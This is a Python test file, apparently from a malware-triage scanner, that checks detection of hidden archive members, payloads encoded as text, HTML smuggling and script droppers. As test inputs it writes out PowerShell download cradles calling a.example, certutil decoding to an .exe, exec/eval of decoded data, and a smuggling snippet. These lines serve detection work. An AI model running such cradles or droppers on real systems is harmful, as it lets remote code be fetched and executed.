    report = analyse(write("a.bin", _BROKEN[name]()))
    assert "archive" not in report.errors
    held = [c for c in report.children if any(
        f["key"] == "section_entropy_high" for f in c.findings)]
    assert len(held) == 1, report.data["archive"]["parse_errors"]


def test_a_sound_archive_says_nothing_of_the_kind(write):
    for number, body in enumerate((_zip_bytes(_BOTH), _streamed(_BOTH), _tar_bytes(_BOTH),
                                   gzip.compress(_HELD), gzip.compress(_HELD) + bytes(512),
                                   _zip_bytes([("d/", b""), *_BOTH]))):
        archive = analyse(write(f"{number}.bin", body)).data["archive"]
        assert archive["parse_errors"] == [], number
        assert not archive.get("unlisted_members") and not archive["damaged_members"]


def test_files_a_zips_directory_does_not_list_are_named_as_such(write):
    joined = _zip_bytes([("first.txt", _TEXT)]) + _zip_bytes([("second.txt", _TEXT)])
    report = analyse(write("a.zip", joined))
    assert sorted(c.path.split("!/")[1] for c in report.children) == ["first.txt", "second.txt"]
    found = next(f for f in report.findings if f["key"] == "archive_unlisted_files")
    assert found["severity"] == "low"
    # A ZIP stored in a ZIP is that member's, and is opened as one.
    inner = _zip_bytes([("x.txt", _TEXT)])
    report = analyse(write("b.zip", _zip_bytes([("inner.zip", inner)], zipfile.ZIP_STORED)))
    assert not any(f["key"] == "archive_unlisted_files" for f in report.findings)


def test_a_zip_reader_and_zipfile_agree_on_sound_archives():
    rng = random.Random(62)
    for method in (zipfile.ZIP_STORED, zipfile.ZIP_DEFLATED, zipfile.ZIP_BZIP2, zipfile.ZIP_LZMA):
        files = [(f"{n}.bin", rng.choice((rng.randbytes(rng.randrange(90_000)),
                                          bytes(rng.randrange(400_000)), b""))) for n in range(8)]
        archive = zips_module.Archive(io.BytesIO(_zip_bytes(files, method)))
        assert [m.name for m in archive.listed] == [name for name, _ in files]
        assert archive.unlisted(10) == [] and archive.problems == []
        for member, (_, body) in zip(archive.listed, files):
            content = archive.contents(member, 1 << 20)
            assert b"".join(iter(lambda: content.read(rng.randrange(1, 70_000)), b"")) == body
            assert content.sound is True


def test_an_empty_or_unreadable_tar_is_not_silent(write):
    data = bytearray(_tar_bytes([("0.txt", b"x")]))
    data[148:156] = b"0000000\x00"
    archive = analyse(write("a.tar", bytes(data))).data["archive"]
    assert any("no header in it reads" in note for note in archive["parse_errors"])


@needs_pefile
def test_a_pyinstaller_programs_own_script_is_opened_first(write):
    """It has no extension, and is the program."""
    members = [(f"lib{n}.dat", "x", bytes([n]) * 50, False) for n in range(30)]
    program = _STUB + build_pyinstaller(members + [("main", "s", b"the script", False)])
    report = analyse(write("a.exe", program), config={**DEFAULT_CONFIG, "archive_max_entries": 8})
    assert report.children[0].path.endswith("!/main")


def test_a_checksum_or_size_that_does_not_hold_is_said(write):
    for name in ("zip, the dropper's checksum", "zip, the dropper's size", "gzip, its checksum"):
        archive = analyse(write("a.bin", _BROKEN[name]())).data["archive"]
        assert archive["unsound_members"] == 1, name
        assert any("checksum" in note for note in archive["parse_errors"])


def test_a_hidden_file_is_found_wherever_a_block_ends(monkeypatch):
    joined = _zip_bytes([("first.txt", _TEXT)]) + _zip_bytes([("second.txt", b"x")])
    for block in (64, 65, 66, 67, 97, 4096):
        monkeypatch.setattr(zips_module, "_BLOCK", block)
        for lead in (*range(4), *range(58, 70)):
            archive = zips_module.Archive(io.BytesIO(bytes(lead) + joined))
            assert [m.name for m in archive.unlisted(9)] == ["first.txt"], (block, lead)


def test_the_search_for_hidden_files_is_bounded():
    marks = b"PK\x03\x04" * 70_000 + _zip_bytes([("a.txt", b"x")])
    archive = zips_module.Archive(io.BytesIO(marks))
    assert archive.unlisted(9) == []
    assert any("not all of it was searched" in note for note in archive.problems)


# v0.7.36: a payload written some other way than base64, and a scan this
# computer cut short.

import errno


_BODY = random.Random(41).randbytes(40_000)


def _each(data, size):
    return [data[i:i + size] for i in range(0, len(data) - size + 1, size)]


_WRITTEN = {
    "hexadecimal": _BODY.hex().encode(),
    "hexadecimal, capitals, lines": _wrapped(_BODY.hex().upper().encode(), 80),
    "url-safe": base64.urlsafe_b64encode(_BODY),
    "base32": base64.b32encode(_BODY),
    "base32, small letters": base64.b32encode(_BODY).lower(),
    "base85": base64.b85encode(_BODY),
    "ascii85, lines": base64.a85encode(_BODY, wrapcol=76),
    "base64 in strings": b"\x00".join(_each(base64.b64encode(_BODY), 200)),
    "base64 in short strings": b"\x00\x00\x00".join(_each(base64.b64encode(_BODY), 48)),
    "hexadecimal in strings": b"\", \"".join(_each(_BODY.hex().encode(), 64)),
    "0x": b", ".join(b"0x%02x" % b for b in _BODY),
    "0x, no leading zeros": b",".join(b"0x%x" % b for b in _BODY),
    "backslash x": b"".join(b"\\x%02x" % b for b in _BODY),
    "assembler": b",".join(b"0%02Xh" % b for b in _BODY),
    "Basic": b",".join(b"&H%02X" % b for b in _BODY),
    "decimal": b",".join(b"%d" % b for b in _BODY),
    "decimal, signed": b", ".join(b"%d" % (b - 256 if b > 127 else b) for b in _BODY),
    "decimal, 32 bits": b", ".join(b"%d" % int.from_bytes(w, "little") for w in _each(_BODY, 4)),
    "uuids": b"\x00".join(str(uuid.UUID(bytes_le=u)).encode() for u in _each(_BODY, 16)),
    "ipv4": b"\x00".join(b"%d.%d.%d.%d" % tuple(a) for a in _each(_BODY, 4)),
    "mac": b"\x00".join(b"-".join(b"%02X" % b for b in m) for m in _each(_BODY, 6)),
}
_BYTES = {
    "a zero after every byte": b"".join(bytes((b, 0)) for b in _BODY),
    "a zero before every byte": b"".join(bytes((0, b)) for b in _BODY),
    "4 zeros after every 4": b"".join(w + bytes(4) for w in _each(_BODY, 4)),
    "32-bit numbers": b"".join(bytes((b, 0, 0, 0)) for b in _BODY),
    "half bytes": b"".join(bytes((b >> 4, b & 15)) for b in _BODY),
}


@pytest.mark.parametrize("wide", [False, True], ids=["ascii", "utf-16"])
@pytest.mark.parametrize("name", sorted(_WRITTEN))
def test_a_payload_is_found_however_it_is_written(name, wide):
    text = _WRITTEN[name]
    text = text.decode().encode("utf-16-le") if wide else text
    for lead in (0x1001, 0x1002):
        found, findings = _runs(_quiet(lead) + b"\x00" * 40 + text + b"\x00" * 40 + _quiet(0x900))
        assert found["payloads"] == 1, found
        span = found["spans"][0]
        assert abs(span["offset"] - lead - 40) <= 40
        assert abs(span["length"] - len(text)) <= 40
        assert 0.75 * len(_BODY) < span["decoded_bytes"] < 1.3 * len(_BODY)
        assert [f["severity"] for f in findings] == ["medium"]


@pytest.mark.parametrize("name", sorted(_BYTES))
def test_a_payload_is_found_however_it_is_spread(name):
    for lead in range(0x1000, 0x1009):
        found, _ = _runs(bytes(range(1, 128)) * 40 + _quiet(lead) + _BYTES[name] + _quiet(0x900))
        assert found["payloads"] == 1, found
        assert abs(found["largest_decoded_bytes"] - len(_BODY)) < 0.1 * len(_BODY)


@pytest.mark.parametrize("name", sorted(_WRITTEN) + sorted(_BYTES))
def test_a_written_payload_across_blocks_is_one(name):
    block = encoded_module._BLOCK
    text = {**_WRITTEN, **_BYTES}[name]
    for start in (block - len(text) // 2, block - 3000, block - 70_000):
        found, _ = _runs(b"\x11" * start + b"\x00" * 40 + text + b"\x00" * 40 + b"\x11" * block, block)
        assert found["payloads"] == 1, (start, found)
        assert abs(found["largest_decoded_bytes"] - len(_BODY)) < 0.3 * len(_BODY)


@pytest.mark.parametrize("name", sorted(_BYTES))
def test_a_spread_payload_may_end_the_file_anywhere(name):
    for cut in range(9):
        found, _ = _runs(_quiet(5000) + _BYTES[name][:len(_BYTES[name]) - cut])
        assert found["payloads"] == 1, (cut, found)


def test_a_net_string_heap_of_uuids_is_one_payload():
    """Each string has its length before it and a flag after it."""
    heap = b"".join(b"I" + str(uuid.UUID(bytes_le=u)).encode("utf-16-le") + b"\x00"
                    for u in _each(_BODY, 16))
    found, _ = _runs(_quiet(5000) + heap + _quiet(5000))
    assert found["forms"] == ["a list of numbers"]


def _pairs():
    """A table of a character set's pairs: even as base85, one letter of
    every two hardly changing."""
    few, letters = random.Random(43), range(33, 127)
    return b"".join(bytes((few.choice(letters), few.choice(row)))
                    for row in (few.sample(letters, 14) for _ in range(80)) for _ in range(200))


@pytest.mark.parametrize("name,data", [
    ("prose", _quiet(60_000)),
    ("prose, UTF-16", b"".join(bytes((b, 0)) for b in _quiet(60_000))),
    ("names", b"\x00".join(b"_ZN%dstd6vectorIiSaIiEE%dpush_back_and_the_rest_of_it%dEv" % (i, i, i)
                         for i in range(3000))),
    ("sixteen-bit table", b"".join(struct.pack("<H", i % 251) for i in range(60_000))),
    ("a small table that is as random", b"".join(
        bytes((b, 0)) for _ in range(20) for b in random.Random(_).sample(range(256), 256))),
    ("counting", b",".join(b"%d" % i for i in range(30_000))),
    ("two hundred hashes", b"\x00".join(h.hex().encode() for h in _each(_BODY[:6400], 32))),
    ("versions", b"\x00".join(b"1.%d.0.%d" % (i % 9, i) for i in range(8000))),
    ("zeros", bytes(200_000)),
    ("a character set", _pairs()),
    ("minified code", b"function(a,b){return(a[b]||(a[b]={}))};" * 2000),
    ("strings nearly as random as encrypted data", b"\x00".join(
        _each(base64.b64encode(bytes(b % 190 for b in _BODY)), 200))),
    ("base64 with a random stretch", base64.b64encode(
        _quiet(60_000) + _BODY[:12_000] + _quiet(60_000))),
    ("a small font in base85", base64.b85encode(_BODY[:9584])),
])
def test_what_ordinary_programs_carry_is_not_a_payload(name, data):
    found, _ = _runs(_quiet(5000) + b"\x00" * 40 + data + b"\x00" * 40 + _quiet(5000))
    assert found["payloads"] == 0, found


@pytest.mark.parametrize("name,size,write_it", [
    ("list", 8800, lambda d: b", ".join(b"0x%02x" % b for b in d).decode().encode("utf-16-le")),
    ("zeros", 17_000, lambda d: b"".join(bytes((b, 0, 0, 0)) for b in d)),
    ("base85", 13_800, lambda d: base64.b85encode(d).decode().encode("utf-16-le")),
])
def test_the_smallest_of_each_is_found_across_blocks(name, size, write_it):
    text, block = write_it(_BODY[:size]), encoded_module._BLOCK
    for part in range(1, 8):
        start = block - len(text) * part // 8
        found, _ = _runs(b"\x11" * start + b"\x00" * 40 + text + b"\x00" * 40 + b"\x11" * block, block)
        assert found["payloads"] == 1, (part, found)


def test_a_few_letters_beside_a_decimal_list_do_not_make_it_hexadecimal():
    text = b"deadbeef, facade, " + _WRITTEN["decimal"]
    assert encoded_module._numbers(text)[-1000:] == _BODY[-1000:]


def _written_zip(*members):
    return b"\x00".join(_each(base64.b64encode(_zip_bytes(list(members))) + b"=" * 200, 200))


def test_an_archive_written_as_text_is_judged_by_its_files():
    script = ("a.py", b"\n".join(b"def f%d(x): return x * %d" % (i, i * i) for i in range(6000)))
    assert _runs(b"\x00" + _written_zip(script) + b"\x00")[0]["payloads"] == 0
    for other in (("b.txt", b"MZ" + b"\x00" * 100), ("c.txt", b"\x7fELF" + b"\x00" * 100),
                  ("d.txt", _BODY[:9000])):
        assert _runs(b"\x00" + _written_zip(script, other) + b"\x00")[0]["payloads"] == 1, other[0]


def test_letters_after_a_base64_payload_do_not_hide_it():
    text = base64.b64encode(_BODY[:39_999]) + b"A" * 400_000
    assert _runs(b"\x00" + text + b"\x00")[0]["payloads"] == 1


@pytest.mark.parametrize("name,unit", [
    ("base64, no gaps", b"QUJD"), ("zeros between", b"\x01\x00" * 700 + b"\x01\x01"),
    ("numbers that stop", b"12," * 1300 + b"zz"), ("long gaps", b"ab" + b" " * 17),
    ("strings that stop", b"QUJD" * 12 + b"\x01" * 17), ("dense that stops", b"!z$Q" * 4000 + b" "),
    ("half bytes that stop", b"\x01\x02" * 4000 + b"\x7f"), ("wide", b"A\x00B\x00C\x00\x01\x01"),
    ("base64 that stops", b"QUJD" * 1360 + b"\x01"), ("wide that stops", b"Q\x00" * 5400 + b"\x01\x01"),
    ("numbers that nearly end", b"12," * 1365 + b"zz"),
])
def test_no_shape_takes_long_over_text_made_to_be_slow(name, unit):
    """One pattern tried again at every letter took 80 s over 100 KB."""
    data = unit * ((2 << 20) // len(unit))
    started = time.process_time()
    _runs(data, 1 << 20)
    assert time.process_time() - started < 6


def test_a_payload_in_uuids_in_a_program_is_held(write):
    report = analyse(write("a.exe", _carrying(_WRITTEN["uuids"])))
    finding = _pe_keys(report)["encoded_data"]
    assert finding["severity"] == "medium"
    assert {e["name"]: e["value"] for e in finding["evidence"]}["forms"] == "a list of numbers"


def _full_disk(monkeypatch, room):
    """Files opened for writing hold `room` bytes between them."""
    left = [room]
    real = Path.open

    class Out:
        def __init__(self, handle):
            self.handle = handle

        def __enter__(self):
            return self

        def __exit__(self, *exc):
            self.handle.close()

        def write(self, block):
            if len(block) > left[0]:
                raise OSError(errno.ENOSPC, "No space left on device", self.handle.name)
            left[0] -= len(block)
            return self.handle.write(block)

    def opened(self, mode="r", *args, **kwargs):
        handle = real(self, mode, *args, **kwargs)
        return Out(handle) if mode == "wb" else handle

    monkeypatch.setattr(Path, "open", opened)


def test_a_full_disk_is_not_a_clean_file(write, monkeypatch, capsys):
    path = write("a.zip", _zip_bytes([("readme.txt", b"words " * 3000), ("b.txt", b"more " * 3000)]))
    assert cli.main(["scan", str(path), "-q"]) == 0
    _full_disk(monkeypatch, 100)
    assert cli.main(["scan", str(path), "-q"]) == 2
    assert "could not be analysed in full" in capsys.readouterr().err
    report = analyse(path)
    assert report.severity == "info" and report.is_unfinished
    assert report.unfinished == ["archive.unpacking"]
    assert "2 member(s)" in report.thin()["archive.unpacking"]
    assert json.loads(report.to_json())["unfinished"] == ["archive.unpacking"]


@needs_pefile
def test_a_member_that_does_not_fit_costs_only_itself(write, monkeypatch):
    path = write("a.zip", _zip_bytes([("big.bin", b"words " * 30_000), ("b.exe", _HELD)]))
    _full_disk(monkeypatch, 100_000)
    given_back, real = [], archives_module.shutil.rmtree
    monkeypatch.setattr(archives_module.shutil, "rmtree",
                        lambda path, **kw: (given_back.append(path), real(path, **kw)))
    report = analyse(path)
    assert any(Path(slot).name == "000001" for slot in given_back)
    assert [c.filename for c in report.children] == ["b.exe"]
    assert report.severity == "medium" and report.is_unfinished
    assert cli.main(["scan", str(path), "-q"]) == 1     # what was found comes first


def test_no_memory_for_an_archive_is_not_a_clean_file(write, monkeypatch):
    def refuse(*args):
        raise MemoryError
    monkeypatch.setattr(archives_module.ArchiveExtractor, "_zip", refuse)
    assert analyse(write("a.zip", _zip_bytes([("b.txt", b"words")]))).unfinished == ["archive.unpacking"]


def test_no_report_says_where_this_computer_unpacks(write, monkeypatch):
    path = write("a.zip", _zip_bytes([("b.exe", _HELD)]))
    _full_disk(monkeypatch, 0)
    report = analyse(path)
    text = report.to_json().replace(json.dumps(report.path), "") + json.dumps(list(envelope_module.envelopes_for(report)))
    assert "No space left" in text and "maltriage-" not in text


def test_nowhere_to_unpack_leaves_the_rest_of_the_scan(tmp_path, monkeypatch):
    (tmp_path / "a.zip").write_bytes(_zip_bytes([("b.txt", b"words")]))
    (tmp_path / "c.txt").write_bytes(b"words")
    def refuse(*args, **kwargs):
        raise PermissionError(errno.EACCES, "Permission denied", "/somewhere/maltriage-x")
    monkeypatch.setattr(tempfile, "mkdtemp", refuse)
    archive, words = analyse_directory(tmp_path)
    assert archive.unfinished == ["staging"] and "somewhere" not in archive.to_json()
    assert archive.data["archive"]["member_count"] == 1
    assert not words.is_unfinished
    assert cli.main(["scan", str(tmp_path), "-q"]) == 2


def test_what_an_antivirus_took_is_not_a_clean_file(write, monkeypatch):
    from maltriage import pipeline
    path = write("a.zip", _zip_bytes([("in.zip", _zip_bytes([("b.txt", b"words")]))]))
    real = pipeline._recurse
    def taken(report, *args):
        if report.filename == "in.zip":
            for member in report.data["archive"]["staged"]:
                Path(member["path"]).unlink()
        real(report, *args)
    monkeypatch.setattr(pipeline, "_recurse", taken)
    report = analyse(path)
    assert not report.unfinished and report.is_unfinished
    assert cli.main(["scan", str(path), "-q"]) == 2


def test_what_a_file_does_to_a_parser_is_not_the_computers_doing():
    from maltriage.models import machine_fault
    virus = OSError(errno.EINVAL, "virus")
    virus.winerror = 225
    for exc, expected in ((gzip.BadGzipFile("not gzip"), False), (ValueError("x"), False),
                          (OSError(errno.EINVAL, "seek"), False), (OSError("no number"), False),
                          (MemoryError(), True), (OSError(errno.ENOSPC, "full"), True),
                          (PermissionError(errno.EACCES, "no"), True), (virus, True)):
        assert machine_fault(exc) is expected, exc


@pytest.mark.parametrize("module", ["__main__.py", "cli.py"])
def test_an_old_python_is_told_so(module, monkeypatch, capsys):
    source = (Path(encoded_module.__file__).parent / module).read_text(encoding="utf-8")
    monkeypatch.setattr(sys, "version_info", (3, 8, 10))
    with pytest.raises(SystemExit) as left:
        exec(compile(source, module, "exec"), {"__name__": "maltriage.x", "__package__": "maltriage"})
    assert left.value.code == 2
    assert "needs Python 3.10 or newer, and this is 3.8" in capsys.readouterr().err


# v0.7.37: a file written as text in a script, a page or a document part.

from maltriage import written as written_module
from maltriage.written import WrittenFileExtractor

_NOISE = random.Random(44).randbytes(30_000)


def _read_text(data, name="a.txt", chunk=65536, config=None, family="unknown"):
    extractor, config = WrittenFileExtractor(), {**DEFAULT_CONFIG, **(config or {})}
    ctx = {"family": family, "extension": Path(name).suffix}
    extractor.begin(Path(name), ctx, config)
    for at in range(0, len(data), chunk):
        extractor.feed(data[at:at + chunk])
    found = extractor.finish(Path(name), ctx, config)
    return found, {f["key"]: f["severity"] for f in extractor.findings(found, config)}, ctx


def _vbs(text, width=900):
    return (b"Dim d\r\nSet x = CreateObject(\"MSXML2.DOMDocument\")\r\n"
            + b"".join(b'longVariableName = longVariableName & "' + part + b'"\r\n'
                       for part in [text[i:i + width] for i in range(0, len(text), width)]))


_CARRIED = {
    "base64": base64.b64encode(_HELD),
    "base64 in lines": _wrapped(base64.b64encode(_HELD), 76),
    "base64 of gzip": base64.b64encode(gzip.compress(_HELD)),
    "base64 of raw deflate": base64.b64encode(zlib.compress(_HELD)[2:-4]),
    "base64 backwards": base64.b64encode(_HELD)[::-1],
    "base64 of XOR": base64.b64encode(bytes(b ^ 0x5A for b in _HELD)),
    "base64, slashes escaped": base64.b64encode(_HELD).replace(b"/", b"\\/"),
    "base64, as in an address": base64.b64encode(_HELD).replace(b"+", b"%2B").replace(b"/", b"%2F"),
    "base64, each piece on its own": b'", "'.join(
        base64.b64encode(p) for p in _each(_HELD + bytes(100 - len(_HELD) % 100), 100)),
    "hexadecimal": _HELD.hex().encode(),
    "decimal": b",".join(b"%d" % b for b in _HELD),
    "0x": b", ".join(b"0x%02x" % b for b in _HELD),
    "0x, a line at a time": b"\r\n    $b += ".join(
        b",".join(b"0x%02x" % b for b in part) for part in _each(_HELD + bytes(16), 16)),
}


@pytest.mark.parametrize("name", sorted(_CARRIED))
def test_a_program_written_in_a_text_is_found_and_opened(name):
    for before, after in ((b"var d = '", b"';\n"), (b"<a>", b"</a>"), (b"", b"")):
        found, keys, ctx = _read_text(before + _CARRIED[name] + after)
        assert keys.get("program_as_text") == "medium", (before, found)
        (title, body), = ctx["written_files"]
        assert title == "text 1.exe" and body[:len(_HELD) - 16] == _HELD[:len(_HELD) - 16]


def test_a_program_written_a_string_at_a_time_is_found():
    for name in ("base64", "hexadecimal"):
        assert "program_as_text" in _read_text(_vbs(_CARRIED[name]))[1]
    utf16 = b"\xff\xfe" + _vbs(_CARRIED["base64"]).decode().encode("utf-16-le")
    for text in (utf16, utf16[2:]):
        assert "program_as_text" in _read_text(text)[1]


@pytest.mark.parametrize("name,script,severity", [
    ("a.vbs", _vbs(base64.b64encode(_NOISE)), "medium"),
    ("a.ps1", b"$d = '" + base64.b64encode(_NOISE) + b"'\n$ErrorActionPreference = 'Stop'\n"
              b"$b = [Convert]::FromBase64String($d)\n", "medium"),
    ("a.js", b"var d = '" + base64.b64encode(_NOISE) + b"'; function f() {}\n"
             b"new ActiveXObject('WScript.Shell');\n", "medium"),
    ("a.js", b"var d = '" + base64.b64encode(_NOISE) + b"'; function f() {}\n"
             b"try { new ActiveXObject('Msxml2.XMLHTTP') } catch (e) {}\n", "low"),
    ("a.txt", base64.b64encode(_NOISE), "low"),
])
def test_random_data_counts_for_more_in_what_windows_runs(name, script, severity):
    assert _read_text(script, name)[1] == {"encoded_data": severity}


_BUILDS = (b"var b=atob(d);var u=new Uint8Array(b.length);var f=new Blob([u]);"
           b"a.href=URL.createObjectURL(f);a.download='x';a.click();")


@pytest.mark.parametrize("what", [
    _NOISE, _zip_bytes([("a.txt", _NOISE[:900])]), _HELD,
    b"\x89PNG\r\n\x1a\n" + _NOISE])
def test_a_page_that_builds_a_download_from_its_own_text_is_held(what):
    text = base64.b64encode(what)
    page = b"<!DOCTYPE html><html><script>var d='" + text + b"';" + _BUILDS + b"</script></html>"
    assert _read_text(page, "a.html")[1]["html_smuggling"] == "medium"
    link = b"<html><a download='x.zip' href='data:application/zip;base64," + text + b"'>Open</a></html>"
    if not what.startswith(b"\x89PNG"):
        assert _read_text(link, "a.html")[1]["html_smuggling"] == "medium"
    # The same without the text, and the same text without the building.
    assert not _read_text(page.replace(text, b"AAAA"), "a.html")[1]
    assert "html_smuggling" not in _read_text(page.replace(_BUILDS, b""), "a.html")[1]
    # A library that can do it is not a page that does.
    assert "html_smuggling" not in _read_text(page[len(b"<!DOCTYPE html><html><script>"):], "a.js")[1]


def _woff(size):
    return b"wOF2" + bytes(4) + struct.pack(">I", size) + _NOISE[:size - 12]


def _wasm(size):
    return b"\x00asm\x01\x00\x00\x00\x00" + bytes((size & 127 | 128, size >> 7 & 127 | 128, size >> 14)) \
        + _NOISE[:size]


@pytest.mark.parametrize("name,data", [
    ("a picture", build_png(zlib.compress(_NOISE))), ("a font", _woff(20_000)),
    ("WebAssembly", _wasm(20_000)),
    ("a certificate", b"0\x82" + struct.pack(">H", 20_000) + _NOISE[:20_000]),
    ("sound", b"RIFF" + struct.pack("<I", 20_000) + _NOISE[:20_000]),
])
def test_what_pages_carry_as_text_is_not_a_payload(name, data):
    script = b"$d = '" + _wrapped(base64.b64encode(data), 64) + b"'\n$env:TEMP\nWrite-Host $d\n"
    assert not _read_text(script, "a.ps1")[1], name
    broken = data[:12] + _NOISE[::-1]
    text = b"$d = '" + base64.b64encode(broken) + b"'\n$env:TEMP\nWrite-Host $d\n"
    assert _read_text(text, "a.ps1")[1] == {"encoded_data": "medium"}, name


def test_the_pictures_of_a_page_are_not_one_text():
    pictures = [build_png(zlib.compress(random.Random(n).randbytes(3000))) for n in range(8)]
    text = b'","'.join(b"data:image/png;base64," + base64.b64encode(p) for p in pictures)
    assert not _read_text(b'<html><script>["' + text + b'"]' + _BUILDS + b"</script>", "a.html")[1]


def test_short_and_plain_texts_say_nothing():
    for text in (b"", b"words", base64.b64encode(b"words " * 2000), b"1, 2, 3, " * 5000,
                 b"\n".join(b"%064x" % (n * n) for n in range(2000)), b"a" * 100_000, b"=" * 9000):
        assert not _read_text(text)[1]


def test_a_file_written_in_a_page_is_analysed_as_a_member(write):
    inner = _zip_bytes([("invoice.exe", _HELD), ("readme.txt", b"words")])
    page = b"<html><body>" + base64.b64encode(inner) + b"</body></html>"
    report = analyse(write("a.html", page))
    archive, = report.children
    assert archive.path.endswith("a.html!/text 1.zip")
    assert [c.path.rsplit("!/", 1)[1] for c in archive.children] == ["invoice.exe", "readme.txt"]
    assert "file_as_text" in {f["key"] for f in report.findings}
    script = base64.b64encode(b"IEX (New-Object Net.WebClient).DownloadString('http://a.example/b')\n"
                              b"$env:TEMP\n" + b"# words\n" * 60)
    report = analyse(write("b.html", b"<html><body>" + script + b"</body></html>"))
    assert report.severity == "medium"
    assert [f["key"] for c in report.children for f in c.findings if f["severity"] == "medium"] == [
        "script_dropper"]


def test_the_reader_of_text_is_bounded_and_says_so():
    text = b"words " * 5000 + base64.b64encode(_HELD)
    found, keys, _ = _read_text(text, config={"written_max_bytes": 20_000})
    assert not keys and "20000 bytes" in found["parse_errors"][0]
    assert "program_as_text" in _read_text(text, chunk=777)[1]


def test_nothing_of_a_text_reaches_the_report(write):
    report = analyse(write("a.vbs", _vbs(_CARRIED["base64"])))
    text = json.dumps(report.data["written"]) + json.dumps(report.findings)
    assert "TVq" not in text and "longVariableName" not in text


@pytest.mark.parametrize("unit", [
    b"QUJD" * 11 + b" ", b"QUJD" * 13 + b"\n", b"1,2,3,4,5,6,7,8,9,10,11,", b"12," * 11 + b"x",
    b"\\x4d" * 11 + b"y", b"data:a/b;base64,", b"QUJD" * 13 + b"= ", b"\\n", b"TVqQ" * 13 + b" ",
    b"0x4d, " * 13 + b"\n" + b" " * 70, b"exec(", b"FromBase64String Assembly]::Load ", b"certutil -decode "])
def test_no_text_takes_long_to_read(unit, tmp_path):
    path = tmp_path / "a.ps1"
    path.write_bytes(b"$a = 1\n$env:TEMP\n" + unit * ((2 << 20) // len(unit)))
    started = time.process_time()
    analyse(path)
    assert time.process_time() - started < 25


@pytest.mark.parametrize("script,shape", [
    (b"$b = [Convert]::FromBase64String($d)\n$x = 1\n[Reflection.Assembly]::Load($b)\n",
     "PowerShell loading a program it decodes"),
    (b"[System.Reflection.Assembly]::Load([Convert]::FromBase64String($d))",
     "PowerShell loading a program it decodes"),
    (b"IEX (New-Object IO.StreamReader((New-Object IO.Compression.GzipStream($s, 0)))).ReadToEnd()",
     "PowerShell running what it decompresses"),
    (b"(New-Object IO.Compression.DeflateStream($s, 0)) | IEX", "PowerShell running what it decompresses"),
    (b'certutil -decode "%TEMP%\\a.txt" "%TEMP%\\a.exe"', "certutil writing out a program"),
    (b"import base64\nexec(base64.b64decode(d))\n", "Python running what it decodes"),
    (b"exec(zlib.decompress(bytes.fromhex(d)))", "Python running what it decodes"),
    (b"eval(atob(d))", "JavaScript running what it decodes"),
    (b"new Function(window.atob(d))()", "JavaScript running what it decodes"),
    (b'powershell -c "iwr http://a.example/b | iex"', "PowerShell download cradle"),
    (b'"iex(iwr http://a.example/b)"', "PowerShell download cradle"),
])
def test_a_script_that_runs_what_it_decodes_is_a_dropper(write, script, shape):
    report = analyse(write("a.txt", script + b"\n"))
    finding = next(f for f in report.findings if f["key"] == "script_dropper")
    assert finding["severity"] == "medium" and shape in finding["evidence"][0]["value"]


@pytest.mark.parametrize("script", [
    b"certutil -decode cert.b64 cert.cer\n", b"$b = [Convert]::FromBase64String($d)\n",
    b"Add-Type; [Reflection.Assembly]::Load('System.Web')\n", b"exec(open('setup.py').read())\n",
    b"var s = atob(d); f(s);\n", b"var x = function(a) { return atob(a) };\n",
    b'{"Aliases": ["iex", "ihy", "ii", "irm", "iwr"], "Commands": ["Invoke-Expression", "Invoke-WebRequest"]}\n'])
def test_half_of_a_shape_is_not_one(write, script):
    assert "script_dropper" not in {f["key"] for f in analyse(write("a.txt", script)).findings}


@pytest.mark.parametrize("extra", [b"\x00", b"\x00" * 5000, b"\r\n"])
def test_zeros_after_a_script_do_not_hide_it(write, extra):
    script = b"IEX (New-Object Net.WebClient).DownloadString('http://a.example/b')\n"
    for text in (script, b"\xff\xfe" + script.decode().encode("utf-16-le")):
        assert analyse(write("a.ps1", text + extra)).severity == "medium"
    assert "program_as_text" in _read_text(_vbs(_CARRIED["base64"]) + extra)[1]


def test_code_after_a_long_payload_is_read(write):
    lead = b"$ErrorActionPreference = 'Stop'\n$d = '" + b"QUJD" * 700_000 + b"'\n"
    report = analyse(write("a.ps1", lead + b"[Reflection.Assembly]::Load([Convert]::FromBase64String($d))\n"))
    assert "script_dropper" in {f["key"] for f in report.findings}
    assert "first and last" in report.thin()["script.script"]


def test_an_elf_whose_section_table_is_zeros_has_none(write):
    program = build_elf(sections=[(".text", 1, 6, b"\x90" * 64)])
    at = struct.unpack_from("<Q", program, 0x28)[0]
    for changed in (program[:at], program[:at] + bytes(5000)):
        keys = {f["key"] for f in analyse(write("a.elf", changed)).findings}
        assert "no_section_headers" in keys
    assert "no_section_headers" not in {f["key"] for f in analyse(write("b.elf", program)).findings}


@pytest.mark.parametrize("name,write_it", [
    ("hexadecimal", lambda d: d.hex().encode()), ("0x", lambda d: b", ".join(b"0x%02x" % b for b in d)),
    ("base64", base64.b64encode), ("backwards", lambda d: base64.b64encode(d)[::-1]),
    ("gzip in base64", lambda d: base64.b64encode(gzip.compress(d))),
    ("strings", lambda d: b"\x00".join(_each(base64.b64encode(d) + b"\x00" * 200, 200))),
])
def test_a_quiet_program_written_in_a_program_is_held(name, write_it):
    """Not random-looking, so nothing else here says anything about it."""
    quiet = build_pe(sections=[(".text", SECTION_CODE, bytes(b & 63 for b in _NOISE))])
    assert not encoded_module._hot(quiet)
    found, findings = _runs(_quiet(5000) + b"\x00" + write_it(quiet) + b"\x00" + _quiet(5000))
    assert [(f["key"], f["severity"]) for f in findings] == [("program_as_text", "medium")], found


def test_an_archive_is_read_to_its_end_whatever_its_length():
    """The last string of many was dropped when it was under 48 letters:
    23 archives of 100, and on Windows the one the test happened to make."""
    for lines in range(5900, 6000, 2):
        script = ("a.py", b"\n".join(b"def f%d(x): return x * %d" % (i, i * i) for i in range(lines)))
        assert _runs(b"\x00" + _written_zip(script) + b"\x00")[0]["payloads"] == 0, lines


def test_two_texts_near_each_other_are_two():
    for size in range(20_000, 20_048, 5):       # a last line of any length
        font = _woff(size)                      # which says how long it is
        script = (b"$d = '" + _wrapped(base64.b64encode(font), 64) + b"'\n$e = '"
                  + base64.b64encode(_quiet(3000)) + b"'\n$env:TEMP\n")
        if base64.b64encode(font)[-1:] == b"=":
            assert not _read_text(script, "a.ps1")[1], size


def test_a_list_that_counts_is_not_a_payload():
    counting = b",".join(b"%d" % (n * 7 % 256) for n in range(30_000))
    assert not _read_text(b"$t = @(" + counting + b")\n$env:TEMP\n", "a.ps1")[1]


def test_a_library_that_writes_pages_is_not_one():
    text = b"var t = '<html><script>'; var d = '" + base64.b64encode(_NOISE) + b"';" + _BUILDS
    assert _read_text(text, "a.js")[1] == {"encoded_data": "low"}
